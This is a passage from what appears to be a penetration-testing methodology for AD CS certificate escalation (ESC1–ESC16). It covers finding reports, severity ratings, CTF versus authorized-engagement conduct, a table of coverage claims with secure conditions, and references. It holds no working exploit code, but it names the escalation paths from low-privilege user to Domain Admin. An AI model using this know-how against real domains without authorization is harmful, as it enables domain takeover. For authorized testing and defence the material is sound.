  or `altSecurityIdentities` — revert them immediately; a left-over UPN swap breaks the
  victim's own logon.

## Reporting and evidence

Structure each finding impact-first, the same way every time:

1. **Title — impact first.** "Any domain user can obtain a Domain Admin logon
   certificate via ESC1 on template `VulnTemplate`" beats "misconfigured template".
2. **Preconditions.** Which principal, which right (enroll / write / ManageCA /
   network position), and the exact object.
3. **PoC.** The `certipy find` line that flagged it, the single request transcript, and
   the Phase 6 impersonation proof — copy-pasteable, one request per step, expected vs.
   actual.
4. **Evidence.** The template/CA attribute dump (certipy JSON or `certutil -v
   -dstemplate` / `-getreg`), the issued cert's subject/SAN, and the restore proof for
   any state you changed. Record issued serials for revocation.
5. **Remediation.** Point at the SECURE config pair for the class (remove
   `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`, require manager approval, clear
   `EDITF_ATTRIBUTESUBJECTALTNAME2`, set EPA Required, enforce strong mapping).

Severity rules of thumb: a path from low-priv user to Domain Admin / DC identity
(ESC1, ESC6, ESC8/11, ESC4→ESC1, ESC7) — Critical; weak-mapping impersonation needing
a pre-existing account write (ESC9/ESC10/ESC14) — High; info-only (web enrollment
exposed but EPA on, docs/enrollment enumeration) — Low/Info.

**CTF vs bounty.** In a CTF the goal is the flag: chase the shortest ESC1/ESC8 path to
DA, strong mapping is usually off, and over-issuance/coercion carry no consequence. In
a bounty or engagement the *demonstration* is the product: single-request, reversible,
authorized, with the strong-mapping reality of Phase 6 respected — a cert that would
not actually log on under Feb-2025 enforcement is at best a hardening note, not a
Critical, and you must say so rather than overclaim.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*. A claim you attacked and
could not break is evidence; a ticked checklist is not. For each, record the method,
the exact object/principal, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A low-priv user can enroll a logon cert as another principal (ESC1/2/3) | every vulnerable-flagged template either denies your enroll right, requires approval/signatures, or has no SAN-in-CSR + auth EKU |
| A requester-supplied SAN is honored CA-wide (ESC6) | `EDITF_ATTRIBUTESUBJECTALTNAME2` is cleared on the CA |
| A CA right converts to domain compromise (ESC7) | neither ManageCA nor ManageCertificates is held by a principal you control |
| Template/PKI-object ACLs let you create a misconfig (ESC4/ESC5) | no write/GenericAll on a template, NTAuth, or Enrollment Services object |
| Coercion + relay yields a victim/DC cert (ESC8/ESC11) | web enrollment is HTTPS+EPA or NTLM-off, and the RPC interface enforces packet privacy |
| A weak/absent mapping lets a cert log on as a target (ESC9/10/14/16) | strong mapping is in full enforcement (Feb-2025 default) and no account-write path re-opens weak mapping |
| An issuance-policy or v1-template quirk escalates (ESC13/ESC15) | no OID-group-linked template is enrollable, and the CA carries the Nov-2024 (CVE-2024-49019) patch |
| An issued impersonation cert actually authenticates | PKINIT and Schannel both reject it under current mapping enforcement |

The one claim you can rarely close from outside without host access: the CA's exact
patch level (ESC15/CVE-2024-49019 and the 2026 CVEs). Name it as a verification the
customer must perform on the CA host, not a property you confirmed on the wire.

## References

- SpecterOps "Certified Pre-Owned" (original AD CS paper, ESC1–ESC8) — https://posts.specterops.io/certified-pre-owned-d95910965cd2
- SpecterOps Certify wiki, escalation techniques (ESC1–ESC16) — https://docs.specterops.io/ghostpack-docs/Certify.wik-mdx/4-escalation-techniques
- SpecterOps, ESC9/ESC10 ("Certificates and Pwnage and Patches, Oh My!") — https://specterops.io/blog/2022/11/09/certificates-and-pwnage-and-patches-oh-my/
- SpecterOps, ESC13 (issuance policy / msDS-OIDToGroupLink) — https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/
- SpecterOps, ESC14 (weak explicit mapping / altSecurityIdentities) — https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/
- SpecterOps Certify wiki, ESC15 EKUwu (Application Policy injection) — https://docs.specterops.io/ghostpack-docs/Certify.wik-mdx/esc15-ekuwu-application-policy-injection
- TrustedSec, "EKUwu: Not just another AD CS ESC" (CVE-2024-49019) — https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc
- Compass Security, "Relaying to AD Certificate Services over RPC" (ESC11) — https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/
- Microsoft Defender for Identity, ESC11 RPC encryption assessment (IF_ENFORCEENCRYPTICERTREQUEST) — https://learn.microsoft.com/en-us/defender-for-identity/security-assessment-enforce-encryption-rpc
- Microsoft KB5014754, certificate-based authentication changes (strong mapping, szOID_NTDS_CA_SECURITY_EXT, enforcement timeline) — https://support.microsoft.com/kb/5014754
- Microsoft KB5005413, mitigating NTLM relay to AD CS (ESC8 — EPA Required / disable NTLM) — https://support.microsoft.com/help/5005413
- HackTheBox, "CVE-2022-26923 (Certifried) explained" (dNSHostName machine-cert escalation) — https://www.hackthebox.com/blog/cve-2022-26923-certifried-explained
- Microsoft schema, ms-DS-OIDToGroupLink (ESC13 mechanism) — https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-oidtogrouplink
- Certipy (ly4k) — https://github.com/ly4k/Certipy
- Encryption Consulting, "Microsoft AD CS Attacks in 2026" (CVE-2026-54121 "Certighost" and 2026 round-up; verify each ID against MSRC) — https://www.encryptionconsulting.com/ad-cs-attacks-2026/
- MSRC advisory, CVE-2026-62810 (AD CS local EoP, heap overflow) — https://msrc.microsoft.com/update-guide/en-US/advisory/CVE-2026-62810
